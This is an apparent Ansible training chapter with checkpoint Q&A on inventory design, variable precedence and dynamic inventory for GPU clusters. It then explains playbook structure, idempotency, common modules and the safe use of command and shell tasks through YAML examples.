- "Static versus dynamic inventory: how would you source it from NetBox or a cloud?"
- "What are `keyed_groups`, `compose`, `constructed`? When `group_by` versus `add_host`?"
- "How do you debug which value of a variable is used?"
- "How would you roll a change out to one rack at a time using inventory?" The answer uses rack groups, `serial` and `--limit`.
- "How do you keep secrets out of inventory?"

### Checkpoint questions (20)

<details>
<summary>1. Compare INI and YAML inventory files, and explain why listing `127.0.0.1:2222` and `127.0.0.1:2200` in an inventory without aliases fails (*Ansible: Up and Running* Chapter 4).</summary>

- **INI vs YAML:** INI is compact for simple host lists, `[group:children]`, and `[group:vars]`. YAML (`all: children: ... hosts: ...`) is cleaner for deeply nested group hierarchies and structured host variables, such as lists and dicts. It is also easy to produce from a generator.
- **The `127.0.0.1:2222` trap:** In `host:port` shorthand, Ansible uses the hostname part, `127.0.0.1`, as the unique identifier (`inventory_hostname`) in its host dictionary. So `127.0.0.1:2222`, `127.0.0.1:2200` and `127.0.0.1:2201` each overwrite the same `127.0.0.1` entry, and only port `2201` survives. Always give each machine a distinct logical alias. For example, use `vagrant1 ansible_port=2222` and `vagrant2 ansible_port=2200`, with `ansible_host=127.0.0.1`.
</details>

<details>
<summary>2. How do special groups (`all`, `ungrouped`), implicit `localhost`, and numeric/alphabetic ranges (`gpu[001:032]`, `web-[a:t]`) work?</summary>

- **`all` and `ungrouped`:** Every defined host belongs to `all`. A host that is not in at least one user-defined group belongs to `ungrouped`.
- **Implicit `localhost`:** If `localhost` is not listed in your inventory, Ansible still accepts `hosts: localhost`. It creates an implicit `localhost` entry with `ansible_connection=local` and the control node's Python interpreter. Implicit `localhost` is NOT included when a play targets `hosts: all`.
- **Ranges:** `gpu[001:032]` expands to `gpu001` through `gpu032`, and it keeps the leading zero padding. `web-[a:t].example.com` expands alphabetically, from `web-a` to `web-t`.
</details>

<details>
<summary>3. What are the main Behavioral Inventory Connection Variables, and when do you need `ansible_shell_type` (*Ansible: Up and Running* Chapter 4)?</summary>

- **`ansible_host`**: the IP address or DNS name to connect to, when it differs from `inventory_hostname`.
- **`ansible_port`**, **`ansible_user`**, **`ansible_ssh_private_key_file`**, and **`ansible_ssh_common_args`**, which is where you put `ProxyJump`.
- **`ansible_connection`**: the transport plugin, such as `ssh`, `local`, `docker`, `winrm`, `network_cli`, `httpapi` or `kubectl`.
- **`ansible_become`**, **`ansible_become_user`**, **`ansible_become_method`**, and **`ansible_python_interpreter`**.
- **`ansible_shell_type`**: By default, Ansible formats remote command wrappers for the Bourne shell, `/bin/sh`. If the remote automation user's default login shell is `csh` or `fish`, command execution fails. Set `ansible_shell_type=csh` or `ansible_shell_type=fish` to fix that.
</details>

<details>
<summary>4. How do `ansible-inventory --graph`, `--list`, `--host <name>`, and `ansible <pattern> --list-hosts` help you inspect and debug an inventory?</summary>

- **`ansible-inventory -i inv --graph`**: prints a visual ASCII tree of all groups, child groups, and member hosts. Add `--vars` if you also want the variables.
- **`ansible-inventory -i inv --host gpu001`**: computes and prints the final merged variable dictionary for `gpu001`, after Ansible resolves every group and host precedence layer.
- **`ansible-inventory -i inv --list --yaml`**: dumps the entire compiled inventory in YAML. Without `--yaml`, the output is JSON.
- **`ansible 'gpu:&rack_r01' -i inv --list-hosts`**: lists the exact hosts that a pattern and `--limit` will target. It does not connect to any machine.
</details>

<details>
<summary>5. How does Ansible load `group_vars/` and `host_vars/`, and why is turning `group_vars/<group>` into a directory useful (*Ansible: Up and Running* Chapter 4)?</summary>

Ansible looks for `group_vars/` and `host_vars/` directories next to the inventory file or directory, and next to the playbook. A group such as `gpu` can use a single file, `group_vars/gpu.yml`, or a directory, `group_vars/gpu/`, that holds several YAML files. Those files can be `main.yml` and `vault.yml`, or `db.yml` and `rabbitmq.yml` as in *Ansible: Up and Running* Chapter 4. Ansible loads every file in the directory in alphabetical order. That lets you keep plaintext parameters in `main.yml` and Ansible-Vault-encrypted secrets in `vault.yml`, without mixing them in one file.
</details>

<details>
<summary>6. Summarize Ansible's Variable Precedence order from lowest to highest, and explain the trap between Role `defaults/` and Role `vars/`.</summary>

From **lowest to highest** precedence:
1. **Role `defaults` (`roles/x/defaults/main.yml`)**: the lowest precedence, meant to be overridden by inventory.
2. **Inventory `group_vars/all`**, then **parent `group_vars`**, then **child `group_vars`**. Ties are broken alphabetically or by `ansible_group_priority`.
3. **Inventory `host_vars/<host>`**.
4. **Host facts (`setup`)**.
5. **Play `vars:` / `vars_files:`** and **Role `vars` (`roles/x/vars/main.yml`)**.
6. **Block / Task `vars:`**, **`include_vars`**, **`set_fact` / `register`**, and **role parameters**.
7. **Extra vars (`-e key=val` or `-e @file.yml`)**: the highest precedence, and they always win.

The trap is between role `defaults/` and role `vars/`. Role `vars/main.yml` sits at level 5, above all inventory `group_vars` and `host_vars`, which sit at levels 2 and 3. So a variable placed in `roles/x/vars/main.yml` cannot be overridden by your environment inventory. Always put configurable role variables in `roles/x/defaults/main.yml`.
</details>

<details>
<summary>7. What happens when both `group_vars/gpu.yml` and `host_vars/gpu033.yml` define a dictionary variable `nccl_env`, and how do you merge them instead?</summary>

By default (`hash_behaviour = replace`), Ansible **completely replaces** a dictionary when a higher precedence layer defines it. It does not deep-merge the two. Suppose `group_vars/gpu.yml` defines `nccl_env: {debug: INFO, ib_hca: mlx5_0}`, and `host_vars/gpu033.yml` defines `nccl_env: {debug: WARN}`. Then `gpu033` **loses the `ib_hca` key**. Instead of turning on the deprecated global `hash_behaviour = merge` setting, give the layers distinct names, such as `nccl_env_defaults` and `nccl_env_override`. Then merge them on purpose with the **`combine` filter**: `{{ nccl_env_defaults | combine(nccl_env_override, recursive=True) }}`.
</details>

<details>
<summary>8. How does `ansible_group_priority` resolve conflicts when a host belongs to two sibling groups at the same hierarchy depth?</summary>

Suppose a host belongs to both `gpu_h100` and `rack_r01`. These are sibling groups at the same parent depth, and both define the same variable. Ansible merges sibling groups in alphabetical order by group name. So `rack_r01` overwrites `gpu_h100`, because `'r' > 'g'`. If you want `gpu_h100` to win, set **`ansible_group_priority: 10`** inside `group_vars/gpu_h100.yml`. The default is `1`. This gives `gpu_h100` higher priority without relying on alphabetical naming tricks.
</details>

<details>
<summary>9. Contrast `ansible.builtin.group_by` and `ansible.builtin.add_host`, and explain when to use `meta: refresh_inventory` (*Ansible: Up and Running* Chapter 4).</summary>

- **`group_by`**: runs against existing hosts in a play. It groups them dynamically, in memory, based on gathered facts or variables. For example, `group_by: key="gpu_model_{{ gpu_model }}"` or `key="{{ ansible_facts.distribution }}"` A later play in the same playbook can then target `hosts: Ubuntu` or `hosts: gpu_model_h100`.
- **`add_host`**: runs on `localhost` after a cloud or VM provisioning task. It inserts a brand-new host into the in-memory inventory for the rest of the run. For example, `name: "{{ new_vm_ip }}"` with `groups: new_nodes`.
- **`meta: refresh_inventory`**: forces Ansible to run the dynamic inventory plugins or scripts again, in the middle of a playbook. Use it when new cloud instances must be discovered from the cloud API.
</details>

<details>
<summary>10. How do Dynamic Inventory Plugins (`gcp_compute`, `aws_ec2`, `azure_rm`, `k8s`, `nb_inventory`) work, and why do their config files require specific filename suffixes?</summary>

Inventory plugins read a small declarative YAML file, such as `prod.gcp_compute.yml`, `aws_ec2.yml`, `azure_rm.yml` or `netbox.yml`. Then they query the provider's API at runtime. Ansible's `auto` inventory plugin decides which plugin should parse a YAML file. It checks the **`plugin:` key**, and it checks that the filename ends with one of that plugin's required suffixes, such as `.gcp_compute.yml` or `aws_ec2.yml`. You can find those suffixes with `ansible-doc -t inventory <plugin>`.
</details>

<details>
<summary>11. What do `filters`, `keyed_groups`, `groups`, `compose`, and `cache` do inside an Inventory Plugin configuration?</summary>

- **`filters`**: server-side API query filters, such as `status = RUNNING` or `labels.env = prod`. The cloud API then returns only the relevant instances.
- **`keyed_groups`**: builds Ansible groups from host attribute values. For example, `key: labels.role, prefix: role` creates `role_gpu` and `role_login`.
- **`groups`**: creates groups from Jinja2 boolean conditions, such as `gpu_a3: "machineType.endswith('a3-highgpu-8g')"`.
- **`compose`**: computes per-host variables from API attributes, such as `ansible_host: networkInterfaces[0].networkIP`.
- **`cache: true`**, with `cache_plugin: jsonfile` and `cache_timeout: 300`: stores API responses on disk. Running ten `ansible` commands in a row then does not hit cloud rate limits, or wait through API pagination, ten times.
</details>

<details>
<summary>12. What is the `ansible.builtin.constructed` inventory plugin, and how does passing a directory to `-i inventories/prod` combine multiple inventory sources (*Ansible: Up and Running* Chapter 4)?</summary>

When `-i inventories/prod` points to a directory, Ansible loads and merges every static file (`.ini`, `.yml`), every dynamic script (`vagrant.py`), and every plugin config (`aws_ec2.yml`, `gcp.yml`), in alphabetical order. Place a `99-constructed.yml` file at the end of that directory. It contains `plugin: ansible.builtin.constructed`. That file lets you synthesize unified groups, such as `groups: { is_h100: "gpu_model == 'H100'" }`, and `keyed_groups`. It works across all the hosts already loaded, whether a host came from bare-metal NetBox, Slurm or a cloud burst provider.
</details>

<details>
<summary>13. What is the CLI contract for a Dynamic Inventory Script (`vagrant.py` / `slurm_inventory.py`), and why is `_meta.hostvars` critical at scale (*Ansible: Up and Running* Chapter 4)?</summary>

An executable dynamic inventory script must support two flags:
1. **`--list`** prints a JSON object that maps group names to host lists. For example: `{"vagrant": {"hosts": ["vagrant1", "vagrant2"]}, "_meta": {"hostvars": {...}}}`.
2. **`--host <hostname>`** prints a JSON dictionary of variables for `<hostname>`.

In early Ansible versions, without `_meta`, a `--list` that returned 2,000 hosts made Ansible run `./script.py --host <node>` 2,000 separate times, one after another. If you return all host variables inside **`"_meta": {"hostvars": { ... }}`** during `--list`, Ansible skips every per-host `--host` call. That cuts inventory load time from minutes to milliseconds.
</details>

<details>
<summary>14. How does the `vagrant.py` dynamic inventory script discover running VMs and extract their SSH connection details?</summary>

1. To implement `--list`, `vagrant.py` runs **`vagrant status --machine-readable`** through `subprocess.check_output`. It then splits each CSV line with `(timestamp, host, key, value) = line.split(',')[:4]`. It collects every `host` where `key == 'state'` and `value == 'running'`.
2. To extract host variables, it runs **`vagrant ssh-config <host>`**. It parses the OpenSSH config block with **`paramiko.SSHConfig()`**. Then it maps `hostname` to `ansible_host`, `int(port)` to `ansible_port`, `user` to `ansible_user`, and `identityfile[0]` to `ansible_private_key_file`.
</details>

<details>
<summary>15. What are the four orthogonal group axes for designing a production GPU cluster inventory?</summary>

1. **Role:** what software runs. The groups are `login`, `gpu`, `slurm_controller`, `slurm_db`, `storage_client`, `monitoring`, `bmc`, `switch_leaf` and `switch_spine`.
2. **Hardware trait:** what drivers and tunings apply. The groups are `gpu_h100`, `gpu_a100`, `gpu_gb200`, `nic_cx7`, `nic_bf3`, `cpu_amd` and `cpu_intel`.
3. **Location / topology:** the failure domains & fabric rails. The groups are `site_dc1`, `pod_a`, `rack_r07`, `rail_0..7` and `nvlink_domain_01`.
4. **Lifecycle:** rollout gating. The groups are `canary`, `maint_window_sat`, `draining` and `retired`.

Combine these axes with intersection patterns, such as `ansible-playbook driver.yml --limit 'gpu_h100:&rack_r07:!retired'`. Then you can target any slice of the AI factory precisely.
</details>

<details>
<summary>16. What authoritative Sources of Truth (SoT) should drive inventory in a large AI factory?</summary>

1. **NetBox / Nautobot (`netbox.netbox.nb_inventory`):** the authoritative DCIM/IPAM for bare-metal servers, racks, U-positions, MACs, IP addresses, BMC interfaces and switch port cabling.
2. **NVIDIA Base Command Manager (BCM):** the authoritative source for node categories, software images and hardware state on BCM-managed clusters.
3. **Cloud APIs / Terraform State (`gcp_compute`, `aws_ec2`, `cloud.terraform.terraform_state`):** the authoritative source for cloud GPU VMs and GKE/EKS node pools.
4. **Slurm (`sinfo`):** the authoritative source for scheduler partition membership and active or drained state.
</details>

<details>
<summary>17. How do you model Out-of-Band BMCs (`Redfish`) in an Ansible inventory alongside the host OS nodes?</summary>

You have two options.
- Store `bmc_address: 10.2.10.1` as a host variable on `gpu001`. Then run Redfish modules with **`delegate_to: localhost`**. Use `community.general.redfish_command` or `redfish_info`, with `baseuri: "{{ bmc_address }}"`.
- Or define a dedicated `[bmc]` group, such as `gpu001-bmc ansible_host=10.2.10.1`. Add `[bmc:vars] ansible_connection=local`. Then playbooks that target `hosts: bmc` make the Redfish HTTPS calls directly from the control node. They never try to SSH into the BMC.
</details>

<details>
<summary>18. Why should you keep separate inventory directories per environment (`inventories/prod`, `inventories/staging`) instead of mixing environments in one file or using Git branches?</summary>

Suppose `prod` and `staging` hosts live in the same inventory file. A playbook that targets `hosts: all` or `hosts: gpu` without `--limit` then changes both staging and production at the same time. `group_vars/all` applies to both as well. Keep **`inventories/prod/`** and **`inventories/staging/`** in separate directories, on the same `main` Git branch. Those directories physically isolate their host lists and `group_vars/` trees. So `-i inventories/staging` can never touch a production host or read a production secret.
</details>

<details>
<summary>19. Why should group names use only letters, digits, and underscores (avoiding hyphens `-`), and why prefix variable names with the role/group name?</summary>

In Jinja2 and Python expressions, such as `groups.gpu_h100`, a hyphen is the subtraction operator. So `gpu-h100` is read as `gpu - h100`. That causes syntax errors or `ansible-inventory` warnings, unless you write `groups['gpu-h100']` with bracket notation everywhere. Prefix your variable names, such as `slurm_cluster_name` or `nvidia_driver_branch`, instead of generic names like `name` or `version`. The prefixes prevent silent variable collisions when a host belongs to 10 different groups and roles.
</details>

<details>
<summary>20. How do you validate inventory completeness in CI before any playbook touches the cluster?</summary>

Run two fast checks in CI on every PR that touches `inventories/`.
1. `ansible-inventory -i inventories/prod --list > /dev/null` checks the YAML or INI syntax and the plugin schemas.
2. A pre-flight play, with `gather_facts: false` and `--check`, uses **`ansible.builtin.assert`** with `that: [ansible_host is defined, rack is defined, bmc_address is defined, gpu_count | int in [4, 8]]`. If a rack tag is missing, or `host_vars` has a typo, the PR fails in 2 seconds. It does not fail halfway through a 500-node rollout.
</details>

## 4.6 Ansible playbooks: tasks, modules, idempotency and check mode

### 1. Playbook anatomy

A playbook is the written version of a runbook. Instead of an engineer reading ten steps from a wiki page and typing each one by hand, the file lists the same steps in order, and Ansible runs them the same way every time. The Friday change that used to depend on who was on shift becomes a file that anyone on the team can read, review and repeat. Picture a runbook that lives in one person's head. When that person is on leave, the change waits. A playbook removes that wait, because the steps and their order are written down and reviewed like any other code.

A playbook looks intimidating the first time you open it, but its shape is simple. It is a list of plays. Each play names the hosts it targets and lists the work for them. Think of a play as one chapter of the runbook, addressed to one group of machines. The file is the whole book, and Ansible reads the chapters from top to bottom.

```yaml
# site.yml
- name: Baseline configuration for all cluster nodes     # play 1
  hosts: cluster
  become: true
  gather_facts: true
  any_errors_fatal: false
  max_fail_percentage: 10
  serial: "20%"                                            # batch rolling execution
  vars:
    ntp_servers: [0.pool.ntp.org, 1.pool.ntp.org]
  pre_tasks:
    - name: Assert supported OS
      ansible.builtin.assert:
        that: ansible_facts['os_family'] in ['Debian', 'RedHat']
        fail_msg: "Unsupported OS {{ ansible_facts['os_family'] }}"
  roles:
    - role: common                                         # roles run after pre_tasks (4.11)
  tasks:
    - name: Install baseline packages
      ansible.builtin.package:
        name: [chrony, rsync, htop, tmux]
        state: present
      tags: [packages]
  post_tasks:
    - name: Record run
      ansible.builtin.copy:
        content: "configured {{ ansible_date_time.iso8601 }} by {{ lookup('env', 'USER') }}\n"
        dest: /etc/ansible-last-run
        mode: "0644"
  handlers:
    - name: Restart chrony
      ansible.builtin.service: { name: chronyd, state: restarted }

- name: Slurm controller only                              # play 2
  hosts: slurm_controller
  become: true
  tasks: [ ... ]
```

Each play runs its phases in a fixed order. `pre_tasks` come first, and then Ansible flushes the handlers that those tasks notified. Next come `roles` and `tasks`, followed by another flush. `post_tasks` run after that, and a final flush picks up anything they notified. Plays run in file order, and each one covers all of its hosts. A later play can use facts that an earlier play gathered.

Here is what happens in the first play of `site.yml`, step by step. Ansible gathers facts from each cluster host. It then runs the OS assertion in `pre_tasks`, which stops the play on an unsupported system before anything is installed. Next it runs the `common` role, then the package task, then the `Record run` task in `post_tasks`. If any task notifies the `Restart chrony` handler, that handler runs at one of the flush points, not in the middle of a task. The order matters because a handler that restarts a service should run only after the file that configures it is in place.

Use separate plays when different host groups need different steps. A play can also act as a **gate**: it checks the state of the world before the destructive play runs. Think of a gate as the security check at an airport. It does not fly the plane, but no plane flies without passing it.

The diagram shows the same sequence. Each flush step is where notified handlers run.

#### Task anatomy and common keywords

Every task has the same shape, and the keywords below are the ones you will set most often. Think of a task as one line on a work order. It names the thing to do, the tool to use, and the rules around it, such as who may run it, when, and what counts as success. Always name a task. The name is what appears in the log and in the documentation, so a good name is the first thing a responder reads in the middle of the night.

```yaml
- name: Ensure the DCGM exporter is running            # always name tasks: it is the log and the documentation
  ansible.builtin.systemd_service:                      # FQCN of the module
    name: dcgm-exporter
    state: started
    enabled: true
    daemon_reload: true
  become: true                                          # privilege escalation for this task
  when: "'gpu' in group_names"                          # conditional (Jinja expression, no braces)
  register: dcgm_result                                 # save the module's return dict
  notify: Restart dcgm-exporter                         # trigger a handler if changed
  tags: [monitoring, dcgm]
  retries: 5                                            # with until: retry loops
  delay: 10
  until: dcgm_result is succeeded
  ignore_errors: false
  changed_when: false                                   # override what counts as a change
  failed_when: dcgm_result.rc not in [0, 3]             # override what counts as failure
  delegate_to: localhost                                # run the task elsewhere for this host's context
  run_once: false
  throttle: 5                                           # at most 5 hosts concurrently on this task
  timeout: 120                                          # per-task timeout (seconds)
  no_log: false                                         # true for secrets
  environment: { HTTP_PROXY: "{{ proxy }}" }
  vars: { x: 1 }                                        # task-scoped variables
  check_mode: false                                     # force run (or skip) even in check mode
  diff: true                                            # show diffs for this task
```

Read the keywords in the example as a set of knobs on one task. `when` decides whether the task runs at all. `register` and `notify` decide what the task leaves behind for later steps. `changed_when` and `failed_when` decide how the result is judged, and `retries`, `delay` and `until` decide whether the task waits and tries again. You will not set all of them on every task, and most tasks use only two or three.

Most keywords can be set at the play, block or task level, and they pass down to the levels below. Examples include `become`, `environment`, `tags`, `when`, `vars` and `ignore_errors`. Run `ansible-doc -t keyword -l` to see the full list. Name tasks as desired states, such as "Ensure X is Y", rather than as actions.

### 2. Idempotency, the heart of playbooks

A playbook runs at 2 AM after a partial failure. Half the hosts were already changed before the run stopped, and nobody is sure which half. The question is whether running it again is safe. An idempotent task makes the answer yes. It changes what is wrong, and it leaves alone what is already right. Every other habit in this chapter exists to protect that property.

A playbook that is safe to run twice is one you can rerun after a half-finished change without fear. That property has a name: idempotency. A module is idempotent when running it again with the same arguments changes nothing. It gets there by comparing the desired state with the actual state before it acts. Does the package exist? Is the file content identical? Does the line already exist? Only when the answer is no does the module make a change.

Think of a light switch that is set to "on" rather than a toggle. Pressing "turn on" when the light is already on changes nothing, which is the behaviour you want from a playbook. A toggle would flip the light off on the second press. Many playbook bugs are toggles in disguise, such as a command that adds a line every time it runs, so the file grows with each rerun.

Your job in a playbook is to keep that property intact. Declarative means you describe the result you want, and the module works out the steps. An imperative command such as `mkdir` describes steps, and it has no idea whether the directory exists already. Start by reaching for the declarative module that manages the thing you care about. Use `package`, `service`, `user`, `file`, `template`, `lineinfile`, `sysctl`, `mount`, `cron`, `git`, `get_url` and `unarchive` before you reach for `command` or `shell`.

Describe the final state, not the steps. Use `state: present`, `absent`, `started`, `latest` or `directory`, and avoid toggles.

When you do need `command` or `shell`, add a guard. `creates:` skips the task if a path already exists. `removes:` skips it if the path is missing. You can also run a `stat` or check task first and gate the step with `when`, or compute `changed_when` from the command's output.

Think of a rendered file as a photograph of the desired state. A timestamp in that photograph changes every time you take a new one, so the file never matches the last run. Keep timestamps, random values and `ansible_date_time` out of rendered content. A file that changes on every run reports `changed` every time, and it triggers its handlers every time too.

Prefer `state: present` over `state: latest` when you want reproducible results. Save `latest` for a patch play where you mean it. Otherwise pin versions, for example `name: "nvidia-driver-550=550.90.07-1"`.

Finally, test the property itself. Run the playbook twice. The second recap must show `changed=0`. Read that recap as the proof. A first run that changes things is expected, and a second run that changes things again means something in the playbook is not idempotent. Molecule automates this check, as covered in 4.13.

Three tasks below apply those rules. Each one is a different case. The first is a guarded command, the second is a read that must never report a change, and the third is a change that happens only in one state.

```yaml
- name: Create the scratch dir once
  ansible.builtin.command: mkdir -p /scratch
  args: { creates: /scratch }                 # skipped if /scratch exists (still, `file` is better)

- name: Read the current DCGM profiling mode (read-only, never "changed")
  ansible.builtin.command: dcgmi profile --status
  register: prof
  changed_when: false
  failed_when: prof.rc != 0 and 'not supported' not in prof.stderr

- name: Enable MIG only if currently disabled
  ansible.builtin.command: nvidia-smi -i 0 -mig 1
  when: "'Disabled' in mig_state.stdout"
  register: mig_set
  changed_when: "'Enabled' in mig_set.stdout"
```

Walk through the third task as Ansible runs it. It checks the `when` condition against the `mig_state` value that an earlier task registered. If MIG is already enabled, the task is skipped, and nothing is sent to the GPU. If MIG is disabled, the command runs, and `changed_when` reads the output to decide whether the state really changed. Without that last line, the task would report `changed` every time it ran.

The first task still uses `command`, so it needs a guard. The `file` module would be cleaner. The second task is a read-only probe that never reports `changed`. The third changes the MIG mode only when it is currently disabled.

If a module can express the state you want, use the module. Keep `command` for the cases where none can. A simple test helps. Ask whether a second run would report a change, and if the answer is yes, ask which part of the task keeps changing before you accept it.

### 3. Module families you will use daily

Modules are the vocabulary of a playbook. A new engineer learns a few families first: packages, files, users, services. Knowing which family a task belongs to tells you which module to reach for, and what check mode will report for it. The families below are the ones you will meet on almost every GPU node.

Think of the module set as a toolbox with labelled drawers. You do not need to memorize every drawer. You need to know where to look when a task calls for a particular tool. To find a module, run `ansible-doc -l | grep -i <topic>`, or read the examples at the end of `ansible-doc ansible.builtin.copy`. The module index for each collection works too, and it is often faster when you are not sure of a module's exact name.

#### Packages and repositories

| Module | Notes |
|---|---|
| `ansible.builtin.package` | Generic; uses the right backend. Package names often differ between distros, so use `when` or vars per OS family |
| `ansible.builtin.apt`, `dnf`/`yum`, `zypper` | Backend-specific: `update_cache`, `cache_valid_time`, `autoremove`, `install_recommends`, `lock_timeout`, `allow_downgrade` |
| `ansible.builtin.apt_repository`, `ansible.builtin.deb822_repository`, `ansible.builtin.yum_repository`, `ansible.builtin.apt_key` (deprecated; use keyrings with `get_url`) | Add NVIDIA CUDA / Docker / Kubernetes repositories securely with signed-by keyrings |
| `ansible.builtin.pip` | Use `virtualenv:` and pinned versions; avoid system Python |
| `ansible.builtin.dpkg_selections`, `ansible.builtin.package_facts` | Hold package versions (e.g. kernel, driver) and inspect installed packages |

Picture a Tuesday morning when the package manager upgrades the kernel on half the nodes, and the NVIDIA driver no longer matches the new kernel. The fix is to hold those packages, so a routine upgrade cannot move them. The task below uses `dpkg_selections` to hold the driver and kernel packages on Debian-family hosts. The `when` line keeps the task away from RedHat-family hosts, which need a different tool for the same job.

```yaml
- name: Hold the NVIDIA driver and kernel to avoid surprise upgrades
  ansible.builtin.dpkg_selections:
    name: "{{ item }}"
    selection: hold
  loop: [nvidia-driver-550, linux-image-generic]
  when: ansible_facts['os_family'] == 'Debian'
```

#### Files, templates and content

`ansible.builtin.file` sets the state of a path to `file`, `directory`, `link`, `absent` or `touch`, along with owner, group, mode and recurse. `copy` places a static file or inline `content:`, and it accepts `backup`, `validate`, `force` and `remote_src`. `template` renders Jinja2 (see 4.4). `lineinfile` ensures one line is present. Pair it with `regexp` and `backrefs`, and be careful, because a regex can match several lines or none.

`blockinfile` manages a block between markers. `replace` rewrites text across a whole file with a regex. `stat` and `find` inspect files, `fetch` pulls them back, and `synchronize` wraps rsync. `unarchive` extracts archives, and `get_url` downloads with `checksum:`. `uri` calls HTTP APIs. `assemble` concatenates fragments, such as a `conf.d` directory. `ini_file` comes from community.general, and `slurp` and `tempfile` round out the group.

Two examples follow: a hardening drop-in, and a checksum-verified download.

```yaml
- name: Install sshd hardening drop-in
  ansible.builtin.copy:
    dest: /etc/ssh/sshd_config.d/10-hardening.conf
    content: |
      PermitRootLogin no
      PasswordAuthentication no
    owner: root
    group: root
    mode: "0644"
    validate: "sshd -t -f %s"        # NOTE: validating a drop-in standalone may need the main config; test carefully
  notify: Reload sshd

- name: Download a release with checksum verification
  ansible.builtin.get_url:
    url: "https://example.com/tool-{{ tool_version }}.tar.gz"
    dest: "/opt/dl/tool-{{ tool_version }}.tar.gz"
    checksum: "sha256:{{ tool_sha256 }}"
    mode: "0644"
```

Test the `validate` line carefully, because a drop-in run on its own may need the main configuration. Walk through the sshd example in order. The `copy` task writes the drop-in only when the content differs. Then `validate` runs `sshd -t -f` against the new file before it replaces the old one. If the check fails, the bad drop-in never lands on the server. The `notify` line restarts or reloads sshd only when the file changed, so a second run does nothing.

The `get_url` example works the same way. The checksum acts as the gatekeeper. If the file already exists with the expected digest, the download is skipped. If the download arrives with a different digest, the task fails and the damaged file is not used.

#### Users, groups, SSH, sudo

Users, groups and SSH keys have their own modules: `user`, `group`, `authorized_key` from ansible.posix, and `known_hosts`. For sudo, `ansible.builtin.lineinfile` with `validate: visudo -cf %s` works, but a drop-in file in `/etc/sudoers.d/` is the better choice. When you manage many users, loop over a data structure instead of writing one task per user.

#### Services and boot

`service` and `systemd_service` manage a service's state, with `daemon_reload`, `masked`, `enabled` and `state`. `ansible.builtin.reboot` reboots a host and waits for it, using `reboot_timeout` and `test_command`. `wait_for` waits for a port, a file or a regex match, and `wait_for_connection` sits beside it.

Kernel and system settings have modules too. Think of kernel parameters as the dials on the machine's control panel. Some dials only need a value for this boot, and others must survive a reboot. Use `ansible.posix.sysctl` to persist kernel parameters, `ansible.posix.mount` for mounts and `community.general.modprobe` to load kernel modules. The table below lists the rest.

| Module | What it manages |
|---|---|
| `community.general.kernel_blacklist` | Blacklisted kernel modules |
| `community.general.timezone`, `ansible.builtin.hostname` | Time zone and host name |
| `ansible.builtin.cron`, `ansible.posix.at` | Scheduled jobs |
| `community.general.alternatives` | Alternative command links |
| `ansible.posix.firewalld`, `community.general.ufw` | Firewall rules |
| `ansible.posix.seboolean`, `ansible.posix.selinux` | SELinux settings |

Picture writing five separate tasks for five kernel settings. Each one would repeat the same file name and the same reload flag, and a typo in one of them would go unnoticed. You set all of these kernel parameters with one loop. The `dict2items` filter turns the settings dictionary into a list of key and value pairs, and the loop then runs the sysctl task once per pair.

```yaml
- name: Kernel parameters for training nodes
  ansible.posix.sysctl:
    name: "{{ item.key }}"
    value: "{{ item.value }}"
    sysctl_file: /etc/sysctl.d/90-ai.conf
    state: present
    reload: true
  loop: "{{ sysctl_settings | dict2items }}"
  vars:
    sysctl_settings:
      vm.swappiness: 1
      net.core.rmem_max: 268435456
      net.core.wmem_max: 268435456
      net.ipv4.tcp_congestion_control: bbr
      kernel.numa_balancing: 0
```

All the settings go to `/etc/sysctl.d/90-ai.conf`, so they persist across reboots. Each loop pass checks its own key against the live value and against the file. Only the keys that differ are written, so the second run reports no change for any setting that already matches.

#### Information, control flow and debugging

Some modules gather information, control the flow of a run, or help you debug one. They do not change the machine's configuration by themselves. Think of them as the instruments on a dashboard, not the controls. The table groups them by job.

| Job | Modules |
|---|---|
| Collect facts | `setup`, `gather_facts` |
| Handle values and checks | `set_fact`, `debug`, `assert`, `fail`, `pause` |
| Steer the run | `meta` (`flush_handlers`, `end_play`, `end_host`, `refresh_inventory`, `clear_facts`) |
| Reuse tasks | `include_tasks`, `import_tasks`, `include_role`, `import_role`, `include_vars` |
| Change the inventory or run commands | `add_host`, `group_by`, `command`, `shell`, `raw`, `script`, `expect` |
| Wait | `wait_for`, `async_status` |

### 4. command, shell, script, raw: when and how

Picture a Friday afternoon. A vendor tool has no Ansible module, and you need it to run once on each of forty nodes. The quick fix is a `command` task, and the risk is that it runs again on every future run. A quick fix needs one command on forty nodes, and no module exists for it. The `command` and `shell` modules fill that gap, but on their own they cannot tell Ansible whether anything changed. This section explains when that gap is acceptable. It also shows how to close the gap with `creates`, `removes` or `changed_when`, so the recap stays honest.

Suppose a playbook needs to run something that no module handles. The module you pick decides what the task can do and how safely it can run again. The table compares the four options.

| Module | Shell features | Use |
|---|---|---|
| `command` | No (no pipes, redirects, `$VAR`, globs) | Default for running an executable; arguments are split safely |
| `shell` | Yes (`/bin/sh -c`) | Pipes, redirects, loops; quote variables with `\| quote` |
| `script` | Runs a local script remotely | Bigger logic that is hard in modules; make idempotent with `creates` |
| `raw` | Raw SSH; no Python needed | Bootstrap Python; network gear |

Only `shell` accepts pipes, redirects and loops. `command` is the default, because it runs an executable without any shell features. Think of `command` as calling a program with a list of arguments, which keeps arguments with spaces or special characters intact. `shell` hands the whole line to a shell, which reads it the way a person typing at a terminal would. That extra power is why `shell` needs more care.

When a module exists, use it. Picture the reviewer who reads your playbook six months later. A `command` task with no guard tells that reviewer nothing about whether it is safe to rerun. When you must run a command, make the task describe its effect on state. Guard it with `creates`, `removes` or `when`, and set `changed_when` and `failed_when` from the command's actual output or exit code. Never rely on stdout parsing without checking `rc`.

Be careful with `shell` when you interpolate variables. Unquoted input can become an injection risk, so pass each value through `"{{ var | quote }}"`. Here is a read-only probe that counts the visible GPUs.

```yaml
- name: Count visible GPUs
  ansible.builtin.shell: nvidia-smi -L | wc -l
  args: { executable: /bin/bash }
  register: gpu_count
  changed_when: false                       # read-only: never reports changed
  failed_when: gpu_count.rc != 0 or (gpu_count.stdout | int) != expected_gpus
  check_mode: false                         # run even under --check (safe, read-only)
```

Walk through the probe as it runs. Ansible starts `/bin/bash`, which runs `nvidia-smi -L` and pipes its listing into `wc -l`, and the count comes back as text in `gpu_count.stdout`. The `failed_when` line converts that text to a number with `int` and compares it with the expected count. A node that shows seven GPUs when eight are expected fails the task at once, and the failure message names the task. The probe reads only, so `changed_when: false` keeps it from reporting a change. `check_mode: false` lets it run even under `--check`. It fails when the command exits non-zero or when the count differs from `expected_gpus`.

